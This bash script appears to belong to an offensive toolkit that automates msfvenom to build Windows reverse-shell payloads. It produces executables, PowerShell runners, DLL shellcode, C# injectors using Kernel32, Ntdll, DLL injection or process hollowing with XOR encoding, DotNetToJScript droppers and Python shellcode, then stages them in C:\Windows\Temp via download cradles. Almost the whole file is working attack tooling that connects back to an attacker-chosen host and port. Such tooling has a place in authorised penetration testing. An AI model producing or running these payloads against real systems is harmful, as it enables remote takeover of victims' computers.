#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

prepare_msfvenom() {
    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi 
}

get_meterpreter_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_format ]]; then
        payload_format="exe"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.exe"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    local cmd="msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f $payload_format -o $payload_output"
    echo "$cmd"
    eval "$cmd"
    if [[ $payload_format == "exe" ]]; then
        generate_windows_download "$payload_output" "C:\\Windows\\Temp\\$payload_output"
    fi
}

get_ps1_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.txt"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f ps1 -o $payload_output >> $trail_log
    local payload=$(cat $payload_output)
    cp $SCRIPTDIR/../ps1/msfvenom_runner.ps1 .
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' msfvenom_runner.ps1    
    generate_iwr_cradle "msfvenom_runner.ps1"
}

get_dll_shellcode_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.c.txt"
    fi
    if [[ -z $target_output ]]; then
        target_output="run_windows_dll_shellcode.dll"
    fi
    cp $SCRIPTDIR/../c/run_windows_dll_shellcode.c .
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f c -o $payload_output >> $trail_log
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' run_windows_dll_shellcode.c
    x86_64-w64-mingw32-gcc -shared -o "$target_output" run_windows_dll_shellcode.c
    generate_windows_download "$target_output" "C:\\Windows\\Temp\\$target_output"
}

get_msfrunner_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shellcode.txt"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="Kernel32"
    fi
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Injection"
    fi
    if [[ $payload_output == *"encoded"* ]]; then
        payload_output="${payload_output/encoded_/}"
    fi
    create_msfvenom_csharp
    encode_msfvenom_xor_csharp
    if [[ -d $target_src_dir ]]; then
        rm -rf $target_src_dir
    fi
    cp -rf $SCRIPTDIR/../cs/Injection .
    mv Injection $target_src_dir
    mv $target_src_dir/Injection.csproj $target_src_dir/$target_src_dir.csproj
    if [[ ! -f $encoded_payload_output ]]; then
        echo "No encoded output found"
        return 1
    fi
    local payload=$(cat $encoded_payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramNtdll.cs
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramKernel32.cs    
    sed -i -E "s/\{payload\}/$payload/g" $target_src_dir/ProgramProcessHollow.cs
    sed -i -E "s/\{ivSeed\}/$ivSeed/g" $target_src_dir/Decoder.cs
    if [[ $InjectionMethod == "Kernel32" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Kernel32/g' $target_src_dir/Program.cs
    elif [[ $InjectionMethod == "Ntdll" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Ntdll/g' $target_src_dir/Program.cs
    elif [[ $InjectionMethod == "DllInjection" ]]; then
        msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f dll -o $target_src_dir.dll >> $trail_log
        sed -i -E 's/\{InjectionMethod\}/DllInjection/g' $target_src_dir/Program.cs
        sed -i -E "s/\{payload_name\}/$target_src_dir.dll/g" $target_src_dir/ProgramDllInjection.cs
        sed -i -E "s/\{http_ip\}/$http_ip/g" $target_src_dir/ProgramDllInjection.cs
        sed -i -E "s/\{http_port\}/$http_port/g" $target_src_dir/ProgramDllInjection.cs
    elif [[ $InjectionMethod == "ProcessHollow" ]]; then
        sed -i -E 's/\{InjectionMethod\}/ProcessHollow/g' $target_src_dir/Program.cs
    else
        echo "Invalid InjectionMethod: $InjectionMethod. Valid options are: Kernel32, Ntdll, DllInjection, ProcessHollow"
        return 1
    fi
    build_dotnet "$target_src_dir"
    if [[ -f $target_zip_file ]]; then
        unzip -o $target_zip_file
    fi
    if [[ -f $target_build_dir/$target_src_dir.exe ]]; then
        generate_windows_download "$target_build_dir\\$target_src_dir.exe" "C:\\Windows\\Temp\\$target_src_dir.exe"
    fi
    echo "c:\\Windows\\Temp\\$target_src_dir.exe"
}


get_reverse_shell_reflective_pe_injection() {
    local url="https://raw.githubusercontent.com/charnim/Invoke-ReflectivePEInjection.ps1/refs/heads/main/Invoke-ReflectivePEInjection.ps1"
    if [[ ! -f Invoke-ReflectivePEInjection.ps1 ]]; then
        wget -q -O Invoke-ReflectivePEInjection.ps1 $url
    fi
    cp $SCRIPTDIR/../ps1/reflective_dll_injection.ps1 .
    if [[ -z $payload_file ]]; then
        echo "Payload file not provided. Please set the payload_file variable before calling get_reverse_shell_reflective_pe_injection."
        return 1
    fi
    sed -i -E "s/\{http_ip\}/$http_ip/g" reflective_dll_injection.ps1
    sed -i -E "s/\{http_port\}/$http_port/g" reflective_dll_injection.ps1
    sed -i -E "s/\{payload_file\}/$payload_file/g" reflective_dll_injection.ps1
    cmd=$(generate_iwr_cradle "reflective_dll_injection.ps1")
    echo "$cmd"
    encode_powershell "$cmd"
    
}

create_msfvenom_csharp() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_oputput=shell.cs
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f csharp -o $payload_output >> $trail_log
}

create_DotNetToJScript() {
    local url="https://github.com/nicholas-yjtang/DotNetToJScript/archive/refs/heads/master.zip"
    if [[ -z $dotnet_project_name ]]; then
        dotnet_project_name="DotNetToJScript"
    fi
    echo "Creating DotNetToJScript project $dotnet_project_name"
    if [[ ! -d $dotnet_project_name ]]; then
        echo "Downloading DotNetToJScript project"
        wget -q $url -O master.zip
        unzip -q master.zip
        rm master.zip
        mv DotNetToJScript-master $dotnet_project_name
    fi    
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.cs"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f csharp -o $payload_output >> $trail_log
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' $dotnet_project_name/ExampleAssembly/ShellClass.cs
    sed -i -E "s/TestClass\.cs/ShellClass.cs/g" $dotnet_project_name/ExampleAssembly/ExampleAssembly.csproj
    dotnet_command="msbuild"
    build_dotnet "$dotnet_project_name"
    target_command="DotNetToJScript.exe ExampleAssembly.dll --lang=Jscript --ver=v4  -c ShellClass -o demo.js"
    run_dotnet "$dotnet_project_name"
    generate_windows_download "$target_build_dir/demo.js" "C:\\Windows\\Temp\\demo.js"
    echo "cmd /c \"cscript.exe c:\\Windows\\Temp\\demo.js\""
}

get_python_shellcode_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.py"
    fi
    cp $SCRIPTDIR/../python/reverse_shell_shellcode.py .
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f py -o $payload_output >> $trail_log
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' reverse_shell_shellcode.py
    generate_windows_download "reverse_shell_shellcode.py"
    echo "python reverse_shell_shellcode.py"
}

get_powershell_reverse_shell_shellcode_cmd() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.ps1"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f psh-cmd -o $payload_output >> $trail_log
    cmd=$(cat $payload_output | sed -E 's/.*powershell\.exe/powershell\.exe/g')
}